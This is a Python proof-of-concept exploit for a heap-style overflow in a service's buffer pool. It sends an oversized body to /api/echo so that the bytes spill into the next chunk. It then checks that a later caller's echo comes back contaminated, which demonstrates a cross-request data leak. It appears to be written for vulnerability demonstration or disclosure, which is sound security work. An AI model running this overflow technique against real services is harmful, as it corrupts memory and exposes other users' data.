#!/usr/bin/env python3
"""v4 Front PoC: fixed-size buffer-pool metadata/data corruption via
POST /api/echo (services/front/buffer_pool.hpp + main.cpp).

The pool hands out chunks (header + 256-byte data region) contiguously
in round-robin order, so consecutive /api/echo calls land in adjacent
memory. The copy into a chunk's
data is never clamped to its capacity: a body longer than 256 bytes
spills into the *next* chunk's header and the start of its data.

Impact demonstrated entirely through the product's own /api/echo
response -- no debug/introspection endpoint involved (an earlier draft
of this PoC used a GET /api/echo/<idx> route that dumped raw pool
metadata; that route made the bug trivially detectable with a plain
HTTP GET and has been removed from main.cpp as a shipping mistake, not
kept as "the exploit"). Here, an attacker's oversized write leaves
leftover bytes in the *next* chunk; an unrelated, later caller who gets
handed that same chunk and writes a short, honest string gets back an
echo contaminated with the attacker's leftover bytes -- a cross-request
data leak caused purely by the corruption, observed through normal API
behavior.

Usage:
    v4_allocator_corruption.py --base-url http://127.0.0.1:8093
"""
import argparse
import sys

import requests


def echo(base_url, data, timeout=5):
    r = requests.post(f"{base_url}/api/echo", json={"data": data}, timeout=timeout)
    r.raise_for_status()
    return r.json()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base-url", default="http://127.0.0.1:8093")
    args = ap.parse_args()

    r = echo(args.base_url, "hello")
    print(f"[*] chunk {r['chunk_index']} echoes back exactly what was sent: {r['echo']!r}")
    assert r["echo"] == "hello"

    overflow_payload = "A" * 280  # > POOL_CHUNK_SIZE (256): spills into the next chunk
    r = echo(args.base_url, overflow_payload)
    overflowing_idx = r["chunk_index"]
    print(f"[*] attacker sends a {len(overflow_payload)}-byte body into chunk {overflowing_idx} (capacity 256)")

    victim_text = "hi"
    r = echo(args.base_url, victim_text)
    victim_idx = r["chunk_index"]
    assert victim_idx == overflowing_idx + 1, "expected the pool to hand out the next chunk in sequence"

    if r["echo"] == victim_text:
        print(f"[-] victim's echo came back clean ({r['echo']!r}) -- bug may be patched", file=sys.stderr)
        return 1

    print(f"[+] confirmed: an unrelated later caller asked to echo {victim_text!r} into chunk "
          f"{victim_idx} (which it never touched before) and got back {r['echo']!r} instead -- "
          "the extra bytes are leftovers from the attacker's overflow into this chunk's header "
          "and data, leaked through a completely ordinary API response.")
    return 0


if __name__ == "__main__":
    sys.exit(main())
